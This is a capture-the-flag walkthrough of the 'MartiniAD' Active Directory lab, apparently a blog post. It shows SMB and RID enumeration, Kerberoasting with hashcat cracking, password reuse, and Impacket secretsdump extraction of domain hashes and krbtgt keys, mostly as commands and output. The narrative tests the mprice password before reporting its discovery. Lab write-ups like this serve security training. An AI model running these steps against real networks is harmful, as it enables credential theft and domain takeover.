---
title: HackSmarter - MartiniAD
author: NeoVirex
categories: [CTF]
tags: [CTF, HackSmarter, Active Directory]
render_with_liquid: false
media_subpath: /images/hacksmarter/hacksmarter_MartiniAD
image:
  path: room.webp

description: "An Active Directory lab focusing on SMB enumeration, RID enumeration, Kerberoasting, password reuse, and domain credential extraction using Impacket SecretsDump."
---

## HackSmarter – MartiniAD Walkthrough

### Objective and Scope

The objective of this challenge was to assess an Active Directory environment, beginning with guest SMB access.
The goal was to enumerate exposed resources, identify valid domain credentials, and investigate privilege escalation opportunities within the domain.

## 1. Reconnaissance

I started with Nmap to identify the exposed services.
The scan revealed several services commonly associated with Active Directory.

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
```

Additional information from the RDP NTLM enumeration:

```text
Target_Name: DRY
NetBIOS_Domain_Name: DRY
NetBIOS_Computer_Name: DC01
DNS_Domain_Name: DRY.MARTINI.BARS
DNS_Computer_Name: DC01.DRY.MARTINI.BARS
Product_Version: 10.0.26100
```

The target was identified as the domain controller:

- Domain: `DRY.MARTINI.BARS`
- Computer: `DC01`
- IP: `10.1.10.199`

## 2. SMB Enumeration

I started enumerating SMB shares using the Guest account.

```bash
nxc smb maritini.hs -u guest -p '' --shares

SMB  10.1.10.199  445  DC01  [*] Windows 11 / Server 2025 Build 26100 x64
SMB  10.1.10.199  445  DC01  [+] DRY.MARTINI.BARS\guest:
SMB  10.1.10.199  445  DC01  [*] Enumerated shares

Share       Permissions
-----       -----------
ADMIN$
C$
IPC$        READ
NETLOGON
notes       READ,WRITE
SYSVOL
```

The enumeration exposed a share named `notes`. Guest authentication worked for enumeration, but I continued investigating the domain rather than relying on the initial share access.

### 2.1 RID Enumeration

I used NetExec to enumerate domain users and groups through RID enumeration.

```bash
nxc smb maritini.hs -u guest -p '' --rid

[+] DRY.MARTINI.BARS\guest:

498:  DRY\Enterprise Read-only Domain Controllers
500:  DRY\Administrator
501:  DRY\Guest
502:  DRY\krbtgt
512:  DRY\Domain Admins
513:  DRY\Domain Users
514:  DRY\Domain Guests
515:  DRY\Domain Computers
1000: DRY\DC01$
1101: DRY\DnsAdmins
1102: DRY\DnsUpdateProxy
1104: DRY\mprice
1105: DRY\athena.t0
1106: DRY\ATHENA_SVC
```

I extracted the discovered usernames from the saved enumeration output:

```bash
grep -oP 'DRY\\\K[^ ]+(?= \(SidTypeUser\))' \
smb-userenumration.txt | sort -u

Administrator
ATHENA_SVC
athena.t0
DC01$
Guest
krbtgt
mprice
```

Three interesting domain accounts were identified: `mprice`, `athena.t0`, and `ATHENA_SVC`.

### 2.2 Configuring Host Resolution

I generated a hosts file using NetExec:

```bash
nxc smb maritini.hs -u guest -p '' --generate-hosts-file hosts
```

After adding the target's hostname mapping to `/etc/hosts`, I could resolve and access the domain controller using its FQDN:

```text
10.1.10.199 DC01.DRY.MARTINI.BARS
```

## 3. Discovering Credentials in the Notes Share

I tested the `mprice` credentials against the domain controller.

```bash
nxc smb DC01.DRY.MARTINI.BARS -u mprice -p '*martini*' --shares

SMB  10.1.10.199  445  DC01  [*] Windows 11 / Server 2025 Build 26100 x64
SMB  10.1.10.199  445  DC01  [+] DRY.MARTINI.BARS\mprice:*martini*

[*] Enumerated shares

Share       Permissions
-----       -----------
ADMIN$
C$
IPC$        READ
NETLOGON    READ
notes       READ,WRITE
SYSVOL      READ
```

The `notes` share was accessible, so I connected using smbclient.

```bash
smbclient //DC01.DRY.MARTINI.BARS/notes -I 10.1.10.199 -W DRY -U 'mprice%*martini*'

smb: \> ls
  .                D        0  Fri Dec  4 02:17:39 2026
  ..             DHS        0  Sat Jan 17 11:38:33 2026
  notes.txt        A      129  Sat Jan 17 11:38:47 2026

smb: \> get notes.txt
```

Reading the file:

```bash
cat notes.txt

- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds

mprice:*martini*
```

The file contained personal notes and the `mprice` credentials.

## 4. Kerberoasting – ATHENA_SVC

Using the `mprice` credentials, I moved to Kerberos enumeration.

I used NetExec to identify accounts with Service Principal Names (SPNs) that could be Kerberoasted.

```bash
nxc ldap DC01.DRY.MARTINI.BARS -u mprice -p '*martini*' --kerberoast kerberoastables.txt --kdcHost 10.1.10.199 --dns-server 10.1.10.199

LDAP  10.1.10.199  389  DC01  [*] Windows 11 / Server 2025 Build 26100
LDAP  10.1.10.199  389  DC01  [*] domain: DRY.MARTINI.BARS

LDAP  10.1.10.199  389  DC01  [+] DRY.MARTINI.BARS\mprice:*martini*

[*] Skipping disabled account: krbtgt
[*] Total of records returned 1

[*] sAMAccountName: ATHENA_SVC
[*] memberOf:
    Remote Management Users
    Remote Desktop Users
```

The tool returned a Kerberos TGS hash for `ATHENA_SVC`.

The Neo4j warning in the original output was unrelated to the successful LDAP authentication and ticket extraction.

### 4.1 Cracking the TGS Hash

I saved the retrieved hash and used Hashcat with mode `13100`.

```bash
hashcat -m 13100 -a 0 kerberoastables.txt /usr/share/wordlists/rockyou.txt
```

The password was successfully recovered:

```text
ATHENA_SVC : 1dirtymartini
```

## 5. Validating ATHENA_SVC Credentials

I tested the recovered password against SMB.

```bash
nxc smb DC01.DRY.MARTINI.BARS -u ATHENA_SVC -p '1dirtymartini' --shares

SMB  10.1.10.199  445  DC01  [*] Windows 11 / Server 2025 Build 26100 x64
SMB  10.1.10.199  445  DC01  [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
[*] Enumerated shares

Share       Permissions
-----       -----------
ADMIN$
C$
IPC$        READ
NETLOGON    READ
notes       READ,WRITE
SYSVOL      READ
```

The credentials were valid.

## 6. Password Reuse – athena.t0

During further enumeration, I tested the recovered password against other discovered accounts.

One of my bulk enumeration attempts produced a NetBIOS connection timeout, so I validated the accounts individually.

The important discovery was that `athena.t0` accepted the same password.

```bash
nxc smb DC01.DRY.MARTINI.BARS -u 'athena.t0' -p '1dirtymartini' --shares

SMB  10.1.10.199  445  DC01  [*] Windows 11 / Server 2025 Build 26100 x64
SMB  10.1.10.199  445  DC01  [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
[*] Enumerated shares

Share       Permissions
-----       -----------
ADMIN$      READ,WRITE
C$          READ,WRITE
IPC$        READ
NETLOGON    READ,WRITE
notes       READ,WRITE
SYSVOL      READ,WRITE
```

The `Pwn3d!` result indicated administrative SMB access to the target.
This was a significant discovery because it provided access beyond the previously tested service account.

## 7. Dumping Domain Credentials – Impacket SecretsDump

With the `athena.t0` account, I attempted to extract credential information from the domain controller.

I used Impacket SecretsDump:
```bash
impacket-secretsdump 'DRY/athena.t0@10.1.10.199' -dc-ip 10.1.10.199
```
The tool requested the account password and successfully proceeded with credential extraction.
output:
```text
[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: [BOOTKEY]
[*] Dumping local SAM hashes
```

The local Administrator account was identified:
```text
Administrator:500:
aad3b435b51404eeaad3b435b51404ee:
920ae267e048417fcfe00f49ecbd4b33:::
```

More importantly, SecretsDump successfully reached the domain credential extraction stage:
```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
```
Selected domain credential results:

```text
Administrator:500:
aad3b435b51404eeaad3b435b51404ee:
d5cad8a9782b2879bf316f56936f1e36:::

krbtgt:502:
aad3b435b51404eeaad3b435b51404ee:
22ebc290e67668629c8d0812662a9c51:::

DRY.MARTINI.BARS\mprice:1104:
aad3b435b51404eeaad3b435b51404ee:
821e97e217ddc6e433ac92e0b92955fc:::

DRY.MARTINI.BARS\athena.t0:1105:
aad3b435b51404eeaad3b435b51404ee:
5f4ae3ddff03f730dd0f1ab97f5849eb:::

DRY.MARTINI.BARS\ATHENA_SVC:1106:
aad3b435b51404eeaad3b435b51404ee:
5f4ae3ddff03f730dd0f1ab97f5849eb:::

DC01$:1000:
aad3b435b51404eeaad3b435b51404ee:
86fc474ce82b2fc18847bfcc5e55cd96:::
```

The extraction also returned domain Kerberos keys, LSA secrets, and machine account information.

The important finding was that the command successfully retrieved domain credential material using DRSUAPI. This demonstrated that `athena.t0` had sufficient directory replication privileges or equivalent authority to perform this extraction.

Notice that `athena.t0` and `ATHENA_SVC` also had the same NT hash in the extracted domain data, confirming password reuse between those accounts.

The cleanup stage displayed a RemoteRegistry service stopping error:

```text
[-] SCMR SessionError:
code: 0x41b - ERROR_DEPENDENT_SERVICES_RUNNING
```
This happened during cleanup, after the credential extraction had already succeeded.

## 8. Extracting the KRBTGT Account

After successfully extracting the domain credentials, I performed a more targeted extraction of the `krbtgt` account.

The `krbtgt` account is particularly important because its secret is used by the domain's Kerberos Key Distribution Center to protect Ticket Granting Tickets.

I used the `-just-dc-user` option to retrieve only the `krbtgt` account.

```bash
impacket-secretsdump -just-dc-user krbtgt 'DRY/athena.t0@10.1.10.199' -dc-ip 10.1.10.199

[*] Dumping Domain Credentials
[*] Using the DRSUAPI method to get NTDS.DIT secrets

krbtgt:502:
aad3b435b51404eeaad3b435b51404ee:
22ebc290e67668629c8d0812662a9c51:::

[*] Kerberos keys grabbed

krbtgt:aes256-cts-hmac-sha1-96:
b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3

krbtgt:aes128-cts-hmac-sha1-96:
bfb79c68ae71254e572fd65dd34f5b5c

krbtgt:0x17:
22ebc290e67668629c8d0812662a9c51

[*] Cleaning up...
```
The extraction successfully returned the NT hash and Kerberos keys for `krbtgt`.

## 9. Conclusion

This challenge demonstrated how weak SMB exposure, password reuse, and excessive Active Directory privileges can create a path to domain credential compromise.
The attack path:

- Guest SMB Enumeration
- RID Enumeration
- Discover Domain Users
- Notes Share
- mprice Credentials
- Kerberoasting: ATHENA_SVC
- Crack Password
- Password Reuse: athena.t0
- Administrative SMB Access
- Impacket SecretsDump
- Domain Credential Extraction
- KRBTGT Hash and Kerberos Keys


**Key techniques:** SMB enumeration, RID enumeration, password discovery, Kerberoasting, password reuse, Impacket SecretsDump, and domain credential extraction.

The most important discovery was that the compromised `athena.t0` account had sufficient privileges to retrieve domain credential material through DRSUAPI.